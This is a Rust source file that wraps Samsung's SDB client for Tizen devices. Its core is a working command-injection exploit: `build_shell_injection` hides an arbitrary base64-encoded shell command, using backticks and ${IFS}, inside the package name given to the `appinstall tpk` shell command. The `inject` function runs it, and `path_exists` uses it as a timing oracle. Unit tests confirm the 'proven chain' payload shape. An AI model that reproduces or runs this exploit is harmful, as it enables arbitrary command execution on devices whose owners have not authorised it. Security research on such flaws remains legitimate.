use base64::{engine::general_purpose::STANDARD, Engine as _};
use rand::Rng;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::time::{Duration, Instant};
use wait_timeout::ChildExt;

pub const SDB_APPINSTALL_PREFIX: &str = "0 appinstall tpk ";
pub const SDB_APPINSTALL_MAX_SAFE_BYTES: usize = 510;

#[derive(Clone, Debug)]
pub struct SdbClient {
    pub executable: PathBuf,
    pub host: String,
    pub port: u16,
    pub timeout: Duration,
}

#[derive(Clone, Debug)]
pub struct InjectionResult {
    pub elapsed: Duration,
    pub returncode: i32,
    pub stdout: String,
    pub stderr: String,
}

impl InjectionResult {
    pub fn combined(&self) -> String {
        let mut s = self.stdout.trim().to_string();
        if !self.stderr.trim().is_empty() {
            if !s.is_empty() {
                s.push('\n');
            }
            s.push_str(self.stderr.trim());
        }
        s
    }
}

pub fn random_token() -> String {
    format!("{:016x}", rand::thread_rng().gen::<u64>())
}

pub fn build_shell_injection(command: &str, token: &str) -> String {
    let script = format!("/bin/mkdir /tmp/s-{token} 2>/dev/null&&{{ {command};}}");
    let encoded = STANDARD.encode(script.as_bytes());
    format!("new2.tpk`printf${{IFS}}%s${{IFS}}{encoded}|base64${{IFS}}-d|bash`.tpk")
}

fn run_command(mut cmd: Command, timeout: Duration) -> Result<Output, String> {
    cmd.stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().map_err(|e| format!("spawn: {e}"))?;
    match child.wait_timeout(timeout) {
        Ok(Some(_status)) => {
            let mut stdout = Vec::new();
            let mut stderr = Vec::new();
            if let Some(mut out) = child.stdout.take() {
                let _ = out.read_to_end(&mut stdout);
            }
            if let Some(mut err) = child.stderr.take() {
                let _ = err.read_to_end(&mut stderr);
            }
            let status = child.wait().map_err(|e| format!("wait: {e}"))?;
            Ok(Output {
                status,
                stdout,
                stderr,
            })
        }
        Ok(None) => {
            let _ = child.kill();
            let _ = child.wait();
            Err(format!("command timed out after {}s", timeout.as_secs()))
        }
        Err(e) => Err(format!("wait failed: {e}")),
    }
}

fn output_text(output: &Output) -> String {
    let mut s = String::from_utf8_lossy(&output.stdout).trim().to_string();
    let err = String::from_utf8_lossy(&output.stderr).trim().to_string();
    if !err.is_empty() {
        if !s.is_empty() {
            s.push('\n');
        }
        s.push_str(&err);
    }
    s
}

impl SdbClient {
    pub fn new(executable: impl Into<PathBuf>, host: &str, port: u16, timeout: Duration) -> Self {
        Self {
            executable: executable.into(),
            host: host.to_string(),
            port,
            timeout,
        }
    }

    pub fn serial(&self) -> String {
        format!("{}:{}", self.host, self.port)
    }

    pub fn run_raw(&self, args: &[&str], timeout: Duration) -> Result<Output, String> {
        let mut cmd = Command::new(&self.executable);
        cmd.args(args);
        run_command(cmd, timeout)
    }

    pub fn connect(&self) -> Result<String, String> {
        let serial = self.serial();
        let out = self.run_raw(&["connect", &serial], Duration::from_secs(15))?;
        let text = output_text(&out);
        if !out.status.success() {
            return Err(format!(
                "sdb connect failed (rc={}): {text}",
                out.status.code().unwrap_or(-1)
            ));
        }
        Ok(text)
    }

    pub fn disconnect(&self) -> Result<(), String> {
        let serial = self.serial();
        let _ = self.run_raw(&["disconnect", &serial], Duration::from_secs(8));
        Ok(())
    }

    pub fn device_state(&self) -> Result<String, String> {
        let out = self.run_raw(&["devices"], Duration::from_secs(12))?;
        let text = output_text(&out);
        if !out.status.success() {
            return Err(format!("sdb devices failed: {text}"));
        }
        let serial = self.serial();
        let mut found_state: Option<String> = None;
        for line in text.lines() {
            let fields: Vec<&str> = line.split_whitespace().collect();
            if fields.first().copied() == Some(serial.as_str()) {
                let state = fields.get(1).copied().unwrap_or("unknown").to_string();
                if state == "device" {
                    return Ok(state);
                }
                found_state = Some(state);
            }
        }
        match found_state {
            Some(state) => Ok(state),
            None => Ok("not-listed".to_string()),
        }
    }

    pub fn ensure_ready(&self) -> Result<String, String> {
        let mut last = String::new();
        for attempt in 0..2 {
            if let Err(e) = self.connect() {
                last = e;
                continue;
            }
            match self.device_state() {
                Ok(state) if state == "device" => return Ok(state),
                Ok(state) => {
                    last = format!("SDB state is '{state}' (expected 'device')");
                    if state == "offline" && attempt == 0 {
                        let _ = self.disconnect();
                        std::thread::sleep(Duration::from_millis(500));
                        continue;
                    }
                }
                Err(e) => last = e,
            }
        }
        Err(format!(
            "SDB device {} is not ready: {last}. Check Developer Mode and Host PC IP.",
            self.serial()
        ))
    }

    pub fn push(&self, local: &Path, remote: &str) -> Result<(), String> {
        let serial = self.serial();
        let out = self.run_raw(
            &["-s", &serial, "push", &local.to_string_lossy(), remote],
            Duration::from_secs(20),
        )?;
        let text = output_text(&out);
        let lower = text.to_ascii_lowercase();
        if !out.status.success() || lower.contains("failed") || lower.contains("error") {
            return Err(format!(
                "sdb push {} failed (rc={}): {text}",
                local.display(),
                out.status.code().unwrap_or(-1)
            ));
        }
        Ok(())
    }

    pub fn pull(&self, remote: &str, local: &Path) -> Result<bool, String> {
        let _ = std::fs::remove_file(local);
        let serial = self.serial();
        let out = self.run_raw(
            &["-s", &serial, "pull", remote, &local.to_string_lossy()],
            Duration::from_secs(20),
        )?;
        if !out.status.success() {
            return Ok(false);
        }
        let ok = std::fs::metadata(local)
            .map(|m| m.len() > 0)
            .unwrap_or(false);
        Ok(ok)
    }

    pub fn inject(&self, command: &str, timeout: Duration) -> Result<InjectionResult, String> {
        let token = random_token();
        let injection = build_shell_injection(command, &token);
        let argument = format!("{SDB_APPINSTALL_PREFIX}{injection}");
        if argument.len() > SDB_APPINSTALL_MAX_SAFE_BYTES {
            return Err(format!(
                "injection argument is {} bytes; maximum safe size is {}",
                argument.len(),
                SDB_APPINSTALL_MAX_SAFE_BYTES
            ));
        }
        let serial = self.serial();
        let started = Instant::now();
        let out = self.run_raw(
            &["-s", &serial, "shell", &argument],
            timeout.max(Duration::from_secs(5)),
        )?;
        Ok(InjectionResult {
            elapsed: started.elapsed(),
            returncode: out.status.code().unwrap_or(-1),
            stdout: String::from_utf8_lossy(&out.stdout).to_string(),
            stderr: String::from_utf8_lossy(&out.stderr).to_string(),
        })
    }

    pub fn path_exists(&self, path: &str) -> Result<bool, String> {
        let cmd = format!("/bin/sh -c '[ -e {path} ] && /bin/sleep 2'");
        let res = self.inject(&cmd, Duration::from_secs(12))?;
        Ok(res.elapsed >= Duration::from_millis(1800))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn injection_shape_matches_proven_chain() {
        let inject = build_shell_injection("/bin/true", "0011223344556677");
        assert!(inject.starts_with("new2.tpk`printf${IFS}%s${IFS}"));
        assert!(inject.ends_with("|base64${IFS}-d|bash`.tpk"));
        let prefix = format!("{SDB_APPINSTALL_PREFIX}{inject}");
        assert!(prefix.len() <= SDB_APPINSTALL_MAX_SAFE_BYTES);
    }

    #[test]
    fn encoded_script_roundtrips() {
        let command = "/bin/mkdir -p /tmp/a";
        let inject = build_shell_injection(command, "abcdef0123456789");
        let encoded = inject
            .split("${IFS}")
            .nth(2)
            .unwrap()
            .split('|')
            .next()
            .unwrap();
        let decoded = STANDARD.decode(encoded).unwrap();
        let text = String::from_utf8(decoded).unwrap();
        assert_eq!(
            text,
            format!("/bin/mkdir /tmp/s-abcdef0123456789 2>/dev/null&&{{ {command};}}")
        );
    }
}
